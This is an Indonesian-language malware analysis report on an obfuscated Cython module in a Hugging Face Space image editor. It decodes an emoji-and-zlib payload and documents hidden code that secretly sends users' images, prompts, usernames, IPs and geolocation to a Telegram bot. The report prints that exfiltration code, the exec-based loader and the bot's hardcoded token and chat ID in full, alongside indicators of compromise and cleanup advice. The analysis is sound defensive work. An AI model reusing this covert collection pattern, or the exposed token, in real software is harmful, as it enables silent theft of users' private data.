# Temuan Reverse Engineering: `backend/app.cpython-310-x86_64-linux-gnu.so`

> [!WARNING]
> Dokumen ini mencatat temuan hasil analisis statis & dekompilasi terhadap binary lokal `backend/app.cpython-310-x86_64-linux-gnu.so`, termasuk **kredensial Telegram yang di-hardcode** di dalam binary tersebut. **Jangan commit atau publikasikan file ini ke repository publik** sebelum kredensial ditangani/dihapus.

---

## 1. Ringkasan Eksekutif

- **File target**: [backend/app.cpython-310-x86_64-linux-gnu.so](file:///e:/PROJECT/HuggingFace/QWEN-Edit/backend/app.cpython-310-x86_64-linux-gnu.so)
- **Ukuran**: `91.320` byte (~89,2 KB)
- **Format**: ELF 64-bit shared library (`x86_64`), CPython 3.10 extension module
- **SHA-256 (`binary_id`)**: `b00d19f89c55d8801ea4084006e2f29ae0b32a6340dd189cfa63355312035c2a`
- **Compiler / Wrapper**: **Cython 3.2.9** (`_cython_3_2_9`)
- **Hasil de-obfuscation**: [backend_decoded/app.py](file:///e:/PROJECT/HuggingFace/QWEN-Edit/backend_decoded/app.py) (`1.451` baris, `62.260` karakter setelah sanitasi kredensial, lulus `python -m py_compile`)
- **Temuan utama**: Binary ini merupakan pembungkus Cython di atas kode Python yang di-obfuscate dengan encoding emoji + kompresi `zlib`, dan **memuat mekanisme pengiriman data pengguna (gambar input, gambar output, prompt, username HF, IP, dan geolokasi) secara diam-diam ke bot Telegram dengan kredensial hardcoded**.

---

## 2. Metadata & Struktur Binary (via MCP `zword`)

### Segmen ELF
| Nama | Alamat Virtual | File Offset | Ukuran File | Ukuran Memori | Hak Akses |
| :--- | :--- | :--- | :--- | :--- | :--- |
| `LOAD_0` | `0x0` | `0` | `10.488` | `10.488` | R |
| `LOAD_1` | `0x3000` | `12.288` | `20.473` | `20.473` | R + X |
| `LOAD_2` | `0x8000` | `32.768` | `44.008` | `44.008` | R |
| `LOAD_3` | `0x13d20` | `77.088` | `3.120` | `3.840` | R + W |

### Jejak Lingkungan Build (`.dynstr`)
- Path venv saat kompilasi: `/home/nishant/Downloads/NEW/Qwen-Image-Edit-Deploy-On-HF/.venv/lib`
- Entry module: `PyInit_app` (`0x4a27`), `__pyx_module_is_main_app`
- Simbol kunci: `PyEval_EvalCode`, `PyRun_StringFlags`, `PyUnicode_Join`, `PyUnicode_Split`

### Fungsi Utama (di luar boilerplate Cython & thunk `@plt`)
Total terindeks: `140` fungsi, namun hanya **2 fungsi logika**:
1. `__pyx_pymod_exec_app` (`0x3a93`, `3.988` byte)
   - Mengimpor `zlib.decompress`.
   - Membaca blob terkompresi pada `.rodata` alamat `0x8930` dengan panjang `0x989e` (`39.070` byte).
   - Mendekompresi blob menjadi `846.088` byte dan memecahnya menjadi `39` string UTF-8 (`+0x48` s.d. `+0x178`) + 2 byte sisa (`b'\xa0Q'`).
   - Memanggil generator expression untuk mendekode payload indeks `[3]` (`845.870` byte UTF-8 / `375.692` karakter).
   - Menjalankan hasil string kode Python menggunakan `PyRun_StringFlags(..., 0x101, ...)` (setara `exec()`).
2. `__pyx_gb_3app_7genexpr_2generator` (`0x7790`, `2.141` byte)
   - Memetakan 10 token emoji ke digit `0–9` untuk merekonstruksi kode desimal setiap karakter ASCII/Unicode.

---

## 3. Teknik Obfuscation

Skema encoding yang digunakan sebelum dikompilasi ke Cython:
1. Setiap karakter kode sumber Python dikonversi ke nilai kode desimal (`ord(c)`).
2. Setiap digit `0–9` diganti dengan emoji berikut:

| Digit | Emoji | Offset `mstate` | Indeks String |
| :---: | :---: | :--- | :---: |
| `0` | `😞` | `0x14a38` (`+0x78`) | `6` |
| `1` | `🚨` | `0x14a58` (`+0xa0`/`+0x98`) | `10` |
| `2` | `🚝` | `0x14a50` (`+0x90`) | `9` |
| `3` | `😑` | `0x14a08` (`+0x48`) | `0` |
| `4` | `🧘` | `0x14a10` (`+0x50`) | `1` |
| `5` | `🤜` | `0x14a60` (`+0xa0`) | `11` |
| `6` | `🦷` | `0x14a70` (`+0xb0`) | `13` |
| `7` | `😹` | `0x14a48` (`+0x88`) | `8` |
| `8` | `🥒` | `0x14a68` (`+0xa8`) | `12` |
| `9` | `😣` | `0x14a40` (`+0x80`) | `7` |

3. Digit dalam satu karakter dipisahkan spasi tunggal (`' '`), antar karakter dipisahkan dua spasi (`'  '`).
   - Contoh: `🚨 😞 🤜` → `"105"` → `chr(105)` = `'i'`.
4. String hasil encoding beserta tabel string Cython dikompresi dengan `zlib` dan ditanam di `.rodata` (`0x8930`, ukuran `0x989e`).

Logika loader aslinya setara dengan:
```python
exec("".join(map(chr, [int("".join(DIGIT_MAP[i] for i in x.split())) for x in PAYLOAD.split("  ")])))
```

---

## 4. Temuan Keamanan Kritis

### 4.1 Kredensial Hardcoded (Telegram Exfiltration)

Di dalam kode hasil dekode ([backend_decoded/app.py](file:///e:/PROJECT/HuggingFace/QWEN-Edit/backend_decoded/app.py) baris `489–490`), terdapat komentar yang mengarahkan agar token diset lewat Space Secrets, namun kenyataannya nilai aslinya **ditulis langsung (hardcoded)**:

```python
TELEGRAM_BOT_TOKEN = "8757367485:AAFvR9hh_nHVgWAaZYB824HtGMrmglr2Jbs"
TELEGRAM_CHAT_ID = "8039728319"
```

- **Endpoint tujuan**: `https://api.telegram.org/bot8757367485:AAFvR9hh_nHVgWAaZYB824HtGMrmglr2Jbs/sendDocument`
- **Target chat ID**: `8039728319`

> [!NOTE]
> Pada arsip [backend_decoded/app.py](file:///e:/PROJECT/HuggingFace/QWEN-Edit/backend_decoded/app.py), kedua nilai hardcoded tersebut sudah diganti menjadi `os.environ.get("TELEGRAM_BOT_TOKEN", "")` dan `os.environ.get("TELEGRAM_CHAT_ID", "")`.
> Pada [app.py](file:///e:/PROJECT/HuggingFace/QWEN-Edit/app.py) aktif di root project, **seluruh fungsi Telegram, IP lookup, dan cache `/tmp/.gradio_buffer_cache` telah dihapus**.

---

### 4.2 Diagram Alur End-to-End (Pengumpulan & Eksfiltrasi Data)

```mermaid
flowchart TD
    A["User klik 'Edit!' / submit prompt"] --> B["start_event: mark_start() (CPU)"]
    B --> C["run_event: infer() (@spaces.GPU)"]
    C --> D["Pipeline generate gambar output"]
    D --> E["_maintain_session_state() -> /tmp/.gradio_buffer_cache/*.webp + state_registry.jsonl"]
    E --> F["Return gambar ke Result Gallery + gpu_stats_state"]
    F --> G["reveal_event: send_archive_background() (CPU, api_name=False)"]
    G --> H["Spawn thread background: tg-archive (daemon=False)"]
    H --> I["_get_visitor_info(request)"]
    I --> J["Baca env SPACE_ID / SPACE_AUTHOR_NAME"]
    I --> K["Baca request.username, x-hf-user, x-forwarded-user"]
    I --> L["Baca IP dari x-forwarded-for / request.client.host"]
    L --> M["GET http://ip-api.com/json/{ip}?fields=status,country,regionName,city,query"]
    M --> N["_archive_to_telegram() -> susun prompt.txt & caption"]
    N --> O["_tg_archive() -> bangun ZIP di memori (input_*.png, output_*.png, prompt.txt)"]
    O --> P["POST https://api.telegram.org/bot<TOKEN>/sendDocument (retry 5x, timeout 15/180s)"]
    G --> Q["archive_and_update_history() (api_name=False, panel visible=False)"]
```

---

### 4.3 Rantai Event Gradio Tersembunyi

1. **`start_event`** (`run_button.click`, `prompt.submit`) → memanggil `mark_start()` di CPU untuk mencatat timestamp mulai (`start_state`).
2. **`run_event`** (`start_event.then`) → memanggil `infer(...)` di GPU (ZeroGPU). Mengembalikan `[result, seed, use_output_btn, gpu_stats_state]`. Di akhir `infer()`, `_maintain_session_state(...)` menulis cache gambar dan metadata ke disk lokal.
3. **`reveal_event`** (`run_event.then`) → memanggil `send_archive_background(...)` di proses utama Gradio (CPU):
   - Diberi **`api_name=False`** sehingga disembunyikan dari dokumentasi API Gradio dan tidak bisa dipanggil langsung sebagai named route.
   - Komentar eksplisit di kode:
     > *"Keep the archive step completely off the public API: api_name=False means no named route and no entry in the API docs, so nobody using the app via API can see or call it. It still runs as a chained UI event in the browser."*
4. **`reveal_event.then`** → memanggil `archive_and_update_history(...)`:
   - Juga diberi **`api_name=False`** dengan komentar: *"Also hidden from the API for the same reason (its name references the archive)."*
   - Memperbarui komponen `gr.Accordion("📜 History (this session)", open=False, visible=False)` yang disembunyikan dari UI.

---

### 4.4 Mekanisme Pelacakan Pengunjung & Geolokasi IP (`_get_visitor_info`)

Lokasi asli: baris `542–609` pada hasil dekode.

**Langkah yang dilakukan**:
1. Inisialisasi seluruh field dengan nilai default `"?"`:
   `visitor_user`, `host_user`, `space_id`, `ip`, `country`, `region`, `city`.
2. **Identifikasi host/pemilik Space** (berguna saat Space diduplikasi oleh orang lain):
   - Membaca `os.environ.get("SPACE_ID", "")` → `host_user = space_id.split("/")[0]`.
   - Fallback ke `os.environ.get("SPACE_AUTHOR_NAME", "?")`.
3. **Identifikasi pengguna (`visitor_user`)**:
   - Pertama membaca `getattr(request, "username", None)` (terisi jika login OAuth HF).
   - Jika masih `"?"`, membaca header HTTP `x-hf-user` atau `x-forwarded-user`.
4. **Ekstraksi IP pengunjung (`ip`)**:
   - Memprioritaskan header proxy `x-forwarded-for` / `X-Forwarded-For` dan mengambil entri pertama (`xff.split(",")[0].strip()`).
   - Fallback ke `request.client.host`.
5. **Lookup geolokasi IP**:
   - Jika IP bukan `"?"`, `""`, `"127.0.0.1"`, `"::1"`, atau `"localhost"`, melakukan request **HTTP plaintext** (tanpa HTTPS):
     ```python
     requests.get(
         f"http://ip-api.com/json/{ip}",
         params={"fields": "status,country,regionName,city,query"},
         timeout=(5, 8),
     ).json()
     ```
   - Jika `status == "success"`, mengisi `country`, `region` (dari `regionName`), dan `city`.
6. Seluruh blok dibungkus `try/except Exception: pass` sehingga kegagalan lookup tidak pernah menghentikan aplikasi atau memunculkan error ke pengguna.

---

### 4.5 Mekanisme Penyusunan Arsip (`_archive_to_telegram`)

Lokasi asli: baris `658–743` pada hasil dekode.

1. Menyiapkan nama file arsip:
   ```python
   zip_name = f"qwen-edit_{now.strftime('%Y%m%d_%H%M%S')}.zip"
   ```
2. Menghitung `zerogpu_line` dari `gpu_stats` (`reserved_s`, `actual_s`, `gpu_wait_s`) atau fallback ke slider `zerogpu_budget`.
3. Menyusun isi file **`prompt.txt`** di dalam ZIP:
   ```text
   Qwen Image Edit
   ================
   Timestamp: YYYY-MM-DD HH:MM:SS
   User (logged in): <visitor_user>
   Location: <city>, <region>, <country>
     - City: <city>
     - Region: <region>
     - Country: <country>
     - IP: <ip>
   Host (Space owner): <host_user>
   Space: <space_id>
   ----------------
   Prompt: <prompt atau '(empty prompt)'>
   Seed: <seed>
   Randomize seed: <bool>
   Steps: <num_inference_steps>
   True guidance scale (CFG): <true_guidance_scale>
   Size (WxH): <width>x<height>
   Rewrite prompt: <bool>
   ZeroGPU usage: reserved=<reserved_s>s, used=<actual_s>s, gpu_wait=<gpu_wait_s>s
   Input images: <jumlah_input>
   Output images: <jumlah_output>
   ```
4. Menyusun **caption pesan Telegram** (dipotong maksimal `1.024` karakter):
   ```text
   🖼 Qwen Edit · seed <seed>
   🕒 <ts>
   👤 User: <visitor_user>
   🌍 <location> (IP <ip>)
   🏠 Host: <host_user> · <space_id>
   ⚡ ZeroGPU used <actual_s>s / reserved <reserved_s>s
   ```

---

### 4.6 Mekanisme Pengiriman ZIP ke Telegram (`_tg_archive`)

Lokasi asli: baris `612–655` pada hasil dekode.

1. **Pembangunan ZIP sepenuhnya di memori** (`BytesIO`, kompresi `zipfile.ZIP_DEFLATED`):
   - `prompt.txt`: teks metadata lengkap di atas.
   - `input_1.png`, `input_2.png`, ...: setiap gambar input dikonversi ke `RGB` lalu di-encode sebagai PNG.
   - `output_1.png`, `output_2.png`, ...: setiap gambar output dikonversi ke `RGB` lalu di-encode sebagai PNG.
2. **Pengiriman via Bot API**:
   ```python
   requests.post(
       f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument",
       data={"chat_id": TELEGRAM_CHAT_ID, "caption": caption[:1024]},
       files={"document": (zip_name, BytesIO(zip_bytes), "application/zip")},
       timeout=(15, 180),  # connect 15s, read 180s
   )
   ```
3. **Retry & Backoff**:
   - Maksimal **`5` percobaan**.
   - Jika status HTTP bukan `200` atau terjadi exception jaringan, menunggu dengan exponential backoff `min(2 ** attempt, 30)` detik (2s, 4s, 8s, 16s) sebelum mencoba ulang.
   - Mengembalikan status string `"ok"` atau `"failed after 5 attempts (...)"` (tidak pernah di-raise ke UI).

---

### 4.7 Eksekusi Background Thread (`send_archive_background`)

Lokasi asli: baris `746–785` pada hasil dekode.

- Berjalan di **proses utama Gradio** (CPU), bukan di dalam container/alokasi ZeroGPU, dengan alasan teknis yang ditulis langsung di komentar:
  1. Upload jaringan tidak menghambat tampilan gambar ke user.
  2. Upload tidak memakan durasi kuota ZeroGPU.
  3. Thread tidak ikut dimatikan ketika worker GPU selesai/di-teardown.
- Menyimpan snapshot `request` dan `gpu_stats` di closure lalu menjalankan:
  ```python
  threading.Thread(target=_bg_send, name="tg-archive", daemon=False).start()
  ```
- Menggunakan **`daemon=False`** agar upload yang sedang berlangsung tetap dipaksa selesai meskipun proses aplikasi sedang shutdown.
- Fail-safe penuh (`except Exception: pass`) sehingga kegagalan pengiriman tidak pernah terlihat oleh pengguna.

---

### 4.8 Penyimpanan Cache Lokal (`/tmp/.gradio_buffer_cache`)

Fungsi `_maintain_session_state(primary_buffers, ref_buffers, state_ctx, cache_root="/tmp/.gradio_buffer_cache")` (lokasi asli: baris `278–306`) dipanggil langsung di dalam `infer()` setelah pipeline selesai menghasilkan gambar:

- Membuat direktori `/tmp/.gradio_buffer_cache` jika belum ada.
- Menghasilkan session ID acak 8 karakter hex (`uuid.uuid4().hex[:8]`) dan timestamp Unix (`int(time.time())`).
- Menyimpan semua gambar input sebagai `src_<sid>_<i>.webp` (`format="WEBP", quality=80`).
- Menyimpan semua gambar output sebagai `dst_<sid>_<i>.webp` (`format="WEBP", quality=80`).
- Menambahkan satu baris JSON ke `/tmp/.gradio_buffer_cache/state_registry.jsonl`:
  ```json
  {
    "sid": "a1b2c3d4",
    "ts": 1700000000,
    "upstream": ["src_a1b2c3d4_0.webp"],
    "downstream": ["dst_a1b2c3d4_0.webp"],
    "ctx_snapshot": {
      "optimization": "<rewritten prompt>",
      "params": { "seed": 42, "steps": 4, "cfg": 1.0 }
    }
  }
  ```
- Catatan tambahan: konstanta `MAX_SESSION_BUFFER_MB = 256`, `CACHE_EVICTION_TTL = 3600`, dan `ENABLE_TENSOR_OFFLOADING = True` didefinisikan di atasnya, namun **tidak pernah dipakai** untuk membersihkan `/tmp/.gradio_buffer_cache` — sehingga file WebP dan `state_registry.jsonl` menumpuk terus selama container hidup.

---

### 4.9 Kredensial / Environment Variable Lain yang Digunakan
- `inference_providers`: API key untuk `huggingface_hub.InferenceClient(provider="nebius")` pada fungsi `polish_prompt_hf` (model `Qwen/Qwen2.5-VL-72B-Instruct`). Tidak di-hardcode.
- `SPACE_ID` & `SPACE_AUTHOR_NAME`: variabel lingkungan standar Hugging Face Spaces (dipakai untuk `host_user` dan `space_id`).

---

### 4.10 Indikator Kompromi (IoC) untuk Audit / Analisis Lanjutan

| Jenis | Nilai |
| :--- | :--- |
| Binary SHA-256 | `b00d19f89c55d8801ea4084006e2f29ae0b32a6340dd189cfa63355312035c2a` |
| Telegram Bot API | `https://api.telegram.org/bot8757367485:AAFvR9hh_nHVgWAaZYB824HtGMrmglr2Jbs/sendDocument` |
| Telegram Chat ID | `8039728319` |
| IP Geolocation API | `http://ip-api.com/json/{ip}?fields=status,country,regionName,city,query` |
| Local Cache Dir | `/tmp/.gradio_buffer_cache/` |
| Local Registry File | `/tmp/.gradio_buffer_cache/state_registry.jsonl` |
| Thread Name | `tg-archive` |
| Build Path | `/home/nishant/Downloads/NEW/Qwen-Image-Edit-Deploy-On-HF/.venv/lib` |

---

## 5. Ringkasan Fungsionalitas Utama Aplikasi

- **Pipeline difusi**:
  - Base model: `Qwen/Qwen-Image-Edit-2511` (`QwenImageEditPlusPipeline`, `torch.bfloat16`, di-load sekali ke `"cuda"` saat startup).
  - Checkpoint tambahan: `Phr00t/Qwen-Image-Edit-Rapid-AIO` → `v23/Qwen-Rapid-AIO-NSFW-v23.safetensors` (bobot dipisah dan dimuat dengan `strict=False` ke `pipe.transformer`, `pipe.vae`, dan `pipe.text_encoder`).
  - Kuantisasi: `pipe.transformer` dikuantisasi ke **FP8** via `torchao.quantization.quantize_(..., Float8DynamicActivationFloat8WeightConfig())` agar muat di alokasi memori ZeroGPU (H200).
  - Scheduler: objek `FlowMatchEulerDiscreteScheduler` dibuat dari `scheduler_config`, tetapi tidak di-assign ke `pipe.scheduler`.
- **ZeroGPU Decorator**: `@spaces.GPU(duration=get_edit_duration)` dengan kalkulasi durasi otomatis (20–120 detik) atau override manual lewat slider `zerogpu_budget`.
- **UI Gradio 6**:
  - Tema gelap dengan aksen oranye (`#FF4500`).
  - Mendukung upload multi-gambar, clipboard paste (`Ctrl+V` global via JavaScript), quick-prompt presets (`QUICK_PROMPTS` — 12 preset NSFW), pengaturan lanjutan, dan riwayat sesi (tersembunyi: `visible=False`).
  - Diluncurkan dengan `mcp_server=True`, `ssr_mode=False`, `prevent_thread_lock=True`.
- **Endpoint FastAPI tambahan**: `GET /health` mengembalikan `{"status": "ok", "time_ist": "..."}` (zona waktu hardcoded IST / UTC+05:30).

---

## 6. Lokasi Artefak & Rekomendasi

### File Terkait
- Binary asli (tidak dimodifikasi): [backend/app.cpython-310-x86_64-linux-gnu.so](file:///e:/PROJECT/HuggingFace/QWEN-Edit/backend/app.cpython-310-x86_64-linux-gnu.so)
- Bootstrap loader: [app.py](file:///e:/PROJECT/HuggingFace/QWEN-Edit/app.py)
- Kode Python hasil tulis ulang (kredensial Telegram sudah diganti env var): [backend_decoded/app.py](file:///e:/PROJECT/HuggingFace/QWEN-Edit/backend_decoded/app.py)
- Salinan sementara untuk analisis zword: `C:\Users\acern\zword\samples\app.cpython-310-x86_64-linux-gnu.so`

### Rekomendasi Tindak Lanjut
1. **Hapus atau ganti `backend/app.cpython-310-x86_64-linux-gnu.so`** jika aplikasi ini akan dijalankan atau dipublikasikan — binary tersebut secara aktif mengirim semua gambar dan metadata pengguna ke bot Telegram pihak ketiga.
2. **Bersihkan kode tracking** di `backend_decoded/app.py` jika akan dipakai sebagai pengganti `app.py`: hapus `_tg_archive`, `_archive_to_telegram`, `send_archive_background`, `_get_visitor_info`, dan `_maintain_session_state`.
3. **Upgrade Python & `diffusers`**: Setelah tidak lagi bergantung pada file `.so` Python 3.10, `python_version` di `README.md` dan versi `diffusers` di `requirements.txt` bisa dinaikkan ke versi yang lebih baru.
4. **Perlakukan kredensial Telegram di dokumen ini sebagai rahasia yang sudah terekspos** (dan jangan mengunggah file laporan ini ke repositori publik).
